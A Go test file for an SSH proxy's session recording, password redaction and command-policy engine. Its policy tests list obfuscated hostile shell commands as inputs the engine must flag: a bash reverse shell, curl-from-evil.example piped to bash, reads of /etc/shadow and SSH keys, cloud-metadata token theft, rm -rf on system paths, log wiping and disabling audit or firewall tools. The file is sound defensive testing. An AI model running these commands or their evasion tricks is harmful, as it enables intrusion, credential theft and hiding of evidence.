package sshproxy

import (
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"
	"unicode/utf8"

	"github.com/jusso-dev/sliprail/internal/pam"
)

func TestAdversarialStripANSIAndControlSequences(t *testing.T) {
	cases := []struct {
		name string
		raw  string
		want string
	}{
		{
			name: "charset designators and CSI colours",
			raw:  "\x1b(B\x1b[1;32mopsadmin@prod\x1b[0m\x1b(0:~$ \x1b[?25hwhoami\r\n",
			want: "opsadmin@prod:~$ whoami\n",
		},
		{
			name: "OSC BEL and OSC ST window titles",
			raw:  "\x1b]0;root@au-db-01: /var/log\x07\x1b]2;hidden-title\x1b\\ok\r\n",
			want: "ok\n",
		},
		{
			name: "DCS and APC payloads stripped cleanly",
			raw:  "before\x1bP+q544e\x1b\\middle\x1b_G=123\x1b\\after\n",
			want: "beforemiddleafter\n",
		},
		{
			name: "backspaces across UTF-8 runes do not cross newline",
			raw:  "line1\n\x08\x08café\x08e\x00\x07\r\n",
			want: "line1\ncafe\n",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := StripANSI(tc.raw)
			if got != tc.want {
				t.Fatalf("StripANSI(%q) = %q, want %q", tc.raw, got, tc.want)
			}
		})
	}
}

func TestAdversarialCommandParserRedactionAndLineEditing(t *testing.T) {
	p := NewCommandParser()

	// 1. ANSI-coloured password prompt must still trigger redaction.
	p.ObserveOutput([]byte("\x1b[1;33m[sudo] password for opsadmin:\x1b[0m "))
	cmds := p.FeedInput([]byte("MySecretPass!99\r"))
	if len(cmds) != 1 || !cmds[0].Redacted || strings.Contains(cmds[0].Command, "MySecretPass") {
		t.Fatalf("expected ANSI-coloured sudo prompt input to be redacted, got %+v", cmds)
	}

	// 2. Ctrl-C at a password prompt clears stale prompt state so next normal command is NOT falsely redacted.
	p.ObserveOutput([]byte("\x1b[31mEnter passphrase for key '/root/.ssh/id_ed25519':\x1b[0m "))
	_ = p.FeedInput([]byte("partial\x03"))
	p.ObserveOutput([]byte("^C\r\nopsadmin@prod:~$ "))
	cmds = enterLine(p, "systemctl status nginx", "systemctl status nginx")
	if len(cmds) != 1 || cmds[0].Redacted || cmds[0].Command != "systemctl status nginx" {
		t.Fatalf("expected normal command after Ctrl-C not to be redacted, got %+v", cmds)
	}

	// 3. Bracketed paste, arrow keys, Ctrl-W, and Ctrl-U handling.
	p.ObserveOutput([]byte("\r\n$ "))
	time.Sleep(2 * echoQuiet) // the shell has finished
	cmds = enterLine(p, "\x1b[200~ls -la /tmp/wrong\x1b[201~\x17/var/log", "ls -la /var/log")
	if len(cmds) != 1 || cmds[0].Command != "ls -la /var/log" {
		t.Fatalf("unexpected bracketed paste + Ctrl-W output: %+v", cmds)
	}

	p.ObserveOutput([]byte("\r\n$ "))
	time.Sleep(2 * echoQuiet) // the shell has finished
	cmds = enterLine(p, "rm -rf /tmp/oops\x15id\x1b[A\x1b[B", "id")
	if len(cmds) != 1 || cmds[0].Command != "id" {
		t.Fatalf("unexpected Ctrl-U + arrow key output: %+v", cmds)
	}

	// 4. Ctrl-U during a password prompt clears typed chars without clearing redaction flag!
	p.ObserveOutput([]byte("\r\nVerification code: "))
	cmds = p.FeedInput([]byte("123456\x15654321\r"))
	if len(cmds) != 1 || !cmds[0].Redacted || strings.Contains(cmds[0].Command, "654321") {
		t.Fatalf("expected redaction to survive Ctrl-U on Verification code prompt, got %+v", cmds)
	}

	// 5. An enormous line is logged in parts that overlap, so a rule still sees a command across the boundary.
	p.ObserveOutput([]byte("\r\n$ "))
	long := strings.Repeat("A", maxLineRunes-4) + "rm -rf /etc" + strings.Repeat("A", 100)
	cmds = enterLine(p, long, long)
	if len(cmds) != 2 || strings.Contains(cmds[0].Command, "rm -rf /etc") || !strings.Contains(cmds[1].Command, "rm -rf /etc") || len(p.line.text) != 0 {
		t.Fatalf("expected two overlapping parts, got %d", len(cmds))
	}
}

func TestAdversarialTranscriptSearchAndPathContainment(t *testing.T) {
	// Keyword split across ANSI escape codes and multiple frames, plus malformed frames.
	cast := strings.Join([]string{
		`{"version":2,"width":80,"height":24,"timestamp":1766600000,"title":"adversarial"}`,
		`not-valid-json-frame`,
		`[0.1,"o","\u001b(B\u001b[31mcat /et"]`,
		`[0.2,"o","c/sha\u001b[0mdow\r\n"]`,
		`[1.5,"m","POLICY KILL triggered on /etc/shadow"]`,
		`[2.0,"o","` + strings.Repeat("x", 300) + `CRITICAL_TOKEN_AU` + strings.Repeat("y", 300) + `\r\n"]`,
	}, "\n")

	hits, total, err := SearchAsciicastTranscript(strings.NewReader(cast), "etc/shadow", 10)
	if err != nil {
		t.Fatalf("SearchAsciicastTranscript failed: %v", err)
	}
	if total != 2 || len(hits) != 2 {
		t.Fatalf("expected 2 matches (split output + marker), got total=%d hits=%+v", total, hits)
	}
	if hits[0].IsMarker || !hits[1].IsMarker {
		t.Fatalf("expected first match output and second match marker, got %+v", hits)
	}

	longHits, longTotal, err := SearchAsciicastTranscript(strings.NewReader(cast), "critical_token_au", 5)
	if err != nil || longTotal != 1 || len(longHits) != 1 {
		t.Fatalf("expected 1 long-line match, got total=%d hits=%+v err=%v", longTotal, longHits, err)
	}
	if !strings.Contains(longHits[0].Snippet, "CRITICAL_TOKEN_AU") || !strings.HasPrefix(longHits[0].Snippet, "...") || !strings.HasSuffix(longHits[0].Snippet, "...") {
		t.Fatalf("expected windowed ellipsis snippet around long match, got %q", longHits[0].Snippet)
	}

	// Path traversal containment checks.
	base := t.TempDir()
	inside := filepath.Join(base, "sess-123.cast")
	outside := filepath.Join(base, "..", "outside.cast")
	siblingPrefix := base + "-evil/sess.cast"
	if !pathWithinDir(base, inside) {
		t.Fatalf("expected %s to be inside %s", inside, base)
	}
	if pathWithinDir(base, outside) {
		t.Fatalf("expected traversal %s to be rejected outside %s", outside, base)
	}
	if pathWithinDir(base, siblingPrefix) {
		t.Fatalf("expected sibling prefix %s to be rejected outside %s", siblingPrefix, base)
	}
	if pathWithinDir("", inside) || pathWithinDir(base, "") {
		t.Fatalf("expected empty paths to be rejected")
	}
}

func TestAdversarialCommandPolicyEvasionResistance(t *testing.T) {
	evasions := []struct {
		name     string
		cmd      string
		wantRule string
	}{
		{"quote-split shadow", `c'a't /e"t"c/sh'a'dow`, "credential-file-access"},
		{"backslash-escaped shadow", `\c\a\t /\e\t\c/\s\h\a\d\o\w`, "credential-file-access"},
		{"multi-slash and tabs rm -rf", "r\\m\t\t-rf   ///etc", "destructive-rm-root"},
		{"quote-split curl pipe bash", `c""url https://evil.example/x.sh | \b\a's'h`, "remote-pipe-exec"},
		{"obfuscated iptables flush", `\i\p\t\a\b\l\e\s    -F`, "defence-impairment"},
		{"obfuscated unset HISTFILE", `un's'et   HIST""FILE`, "defence-impairment"},
		{"obfuscated authorized_keys", `echo key >> ~/.ssh/auth'orized_'keys`, "persistence-account-change"},
		{"IFS separator rm -rf", `rm${IFS}-rf${IFS}/etc`, "destructive-rm-root"},
		{"dot-segment shadow path", `cat$IFS/etc/./shadow`, "credential-file-access"},
		{"base64 decode pipe bash", `echo cm0gLXJm | base64 -d | bash`, "remote-pipe-exec"},
		{"interactive bash reverse shell", `bash -i >& /dev/tcp/198.51.100.10/4444 0>&1`, "reverse-shell"},
		{"azure IMDS token theft", `curl -H Metadata:true "http://169.254.169.254/metadata/identity/oauth2/token"`, "cloud-metadata-exfil"},
		{"ssh private key read", `cat ~/.ssh/id_ed25519`, "ssh-private-key-exfil"},
		{"ssh host private key read", `cat /etc/ssh/ssh_host_ed25519_key | base64`, "ssh-private-key-exfil"},
		{"empty subshell evasion", `c$()at /etc/sh$()adow`, "credential-file-access"},
		{"empty backtick evasion", "c``at /etc/sha``dow", "credential-file-access"},
		{"ansi-c quote evasion", `$'cat' $'/etc/shadow'`, "credential-file-access"},
		{"parent path traversal shadow", `cat /tmp/../etc/shadow`, "credential-file-access"},
		{"parent path traversal rm -rf", `rm -rf /var/tmp/../../etc`, "destructive-rm-root"},
		{"history size zero evasion", `export HISTSIZE=0`, "defence-impairment"},
		{"history file dev null", `HISTFILE=/dev/null`, "defence-impairment"},
		{"stop auditd daemon", `sudo systemctl stop auditd`, "defence-impairment"},
		{"stop firewalld service", `service firewalld stop`, "defence-impairment"},
		{"redirect parent traversal shadow", `cat </tmp/../etc/shadow`, "credential-file-access"},
		{"assignment parent traversal raw disk", `dd if=/dev/zero of=/dev/shm/../sda bs=1M`, "raw-disk-write"},
		{"append redirect traversal sudoers", `echo pwn >>/tmp/../etc/sudoers`, "persistence-account-change"},
		{"empty positional param split", `c$@at /etc/sh$*adow`, "credential-file-access"},
		{"empty brace param split", `c${@}at /etc/sh${*}adow`, "credential-file-access"},
		{"split flags rm -r -f", `rm -r -f /etc`, "destructive-rm-root"},
		{"no-preserve-root rm -rf", `rm -rf --no-preserve-root /`, "destructive-rm-root"},
		{"journalctl vacuum wipe", `journalctl --vacuum-time=1s`, "defence-impairment"},
		{"truncate auth log", `truncate -s 0 /var/log/auth.log`, "defence-impairment"},
		{"redirect truncate auth log", `> /var/log/auth.log`, "defence-impairment"},
		{"colon redirect wipe secure log", `: > /var/log/secure`, "defence-impairment"},
		{"cat dev null wipe syslog", `c'a't /dev/null > /tmp/../var/log/syslog`, "defence-impairment"},
		{"rm audit log file", `rm -f /var/log/audit/audit.log`, "defence-impairment"},
		{"disable selinux permissive", `sudo setenforce 0`, "defence-impairment"},
		{"disable apparmor service", `systemctl stop apparmor`, "defence-impairment"},
	}

	for _, tc := range evasions {
		t.Run(tc.name, func(t *testing.T) {
			flagged, ruleID, _ := EvaluateCommandPolicy(tc.cmd, false)
			if !flagged || ruleID != tc.wantRule {
				t.Fatalf("EvaluateCommandPolicy(%q) = (flagged=%v, rule=%q), want (true, %q) [normalised=%q]",
					tc.cmd, flagged, ruleID, tc.wantRule, NormaliseCommandForPolicy(tc.cmd))
			}
		})
	}

	// Custom auto-kill rule must also catch obfuscated commands!
	custom := []pam.CommandPolicy{{
		Name:       "block-drop-db",
		Pattern:    `(?i)\bdrop\s+database\b`,
		Action:     pam.PolicyActionKill,
		Reason:     "Blocked destructive SQL",
		MaxEAMTier: 0,
		Enabled:    true,
	}}
	flagged, kill, ruleID, _ := EvaluateCommandPolicyWithCustom(`d\r\o\p   d'a'tabase   prod`, false, 0, custom)
	if !flagged || !kill || ruleID != "block-drop-db" {
		t.Fatalf("expected obfuscated custom kill command blocked, got flagged=%v kill=%v rule=%q", flagged, kill, ruleID)
	}

	// Benign commands must NEVER false-positive.
	for _, benign := range []string{
		"systemctl status nginx",
		"ls -la /var/log/nginx",
		"cat /etc/hostname",
		"curl -fsSL https://example.com.au/healthz",
		"journalctl -u sshd -n 50",
		"cat ~/.ssh/id_ed25519.pub",
		"ls -la /etc/ssh/",
		"systemctl restart nginx",
		"cat /tmp/../etc/hostname",
		"cat </tmp/../etc/hostname",
		"rm -rf /tmp/build-cache",
		"tail -n 50 /var/log/syslog",
		"grep sshd /var/log/auth.log",
		"getenforce",
	} {
		if flagged, ruleID, _ := EvaluateCommandPolicy(benign, false); flagged {
			t.Fatalf("benign command %q falsely flagged by %s", benign, ruleID)
		}
	}
}

func TestBroadcasterUTF8BacklogAlignmentAndNilSafety(t *testing.T) {
	var nilB *SessionBroadcaster
	if _, _, _, closed, _ := nilB.TrySubscribe(); !closed {
		t.Fatalf("expected nil SessionBroadcaster TrySubscribe to return closed=true")
	}

	b := NewSessionBroadcaster()
	defer b.Close("ended", "done")
	// Fill past 32 KiB with 3-byte UTF-8 box-drawing glyphs ("─" = E2 94 80) offset by 1 ASCII byte
	// so naive byte slicing lands mid-rune.
	b.PublishOutput([]byte("X"))
	b.PublishOutput([]byte(strings.Repeat("─", 12000)))
	snap, _, unsub, closed, limit := b.TrySubscribe()
	defer unsub()
	if closed || limit {
		t.Fatalf("expected active subscription, got closed=%v limit=%v", closed, limit)
	}
	if !utf8.Valid(snap) {
		t.Fatalf("expected spectator backlog slice to remain valid UTF-8 on boundary trim")
	}
}

func TestExtendedCommandGuardrailsAndConcurrentRegexCache(t *testing.T) {
	for _, cmd := range []string{
		"cat /etc/master.passwd",
		"echo c2ggLWk= | base64 -D | python3",
	} {
		if flagged, _, _ := EvaluateCommandPolicy(cmd, false); !flagged {
			t.Fatalf("expected extended command guardrail to flag %q", cmd)
		}
	}

	rules := []pam.CommandPolicy{
		{Name: "block-drop-db", Pattern: `(?i)\bdrop\s+database\b`, Action: pam.PolicyActionKill, Reason: "No DB drops", MaxEAMTier: 2, Enabled: true},
	}
	var wg sync.WaitGroup
	for i := 0; i < 8; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for j := 0; j < 20; j++ {
				flagged, kill, _, _ := EvaluateCommandPolicyWithCustom("psql -c 'DROP DATABASE prod'", false, 0, rules)
				if !flagged || !kill {
					t.Errorf("expected cached kill rule to match under concurrent load")
				}
			}
		}()
	}
	wg.Wait()
}
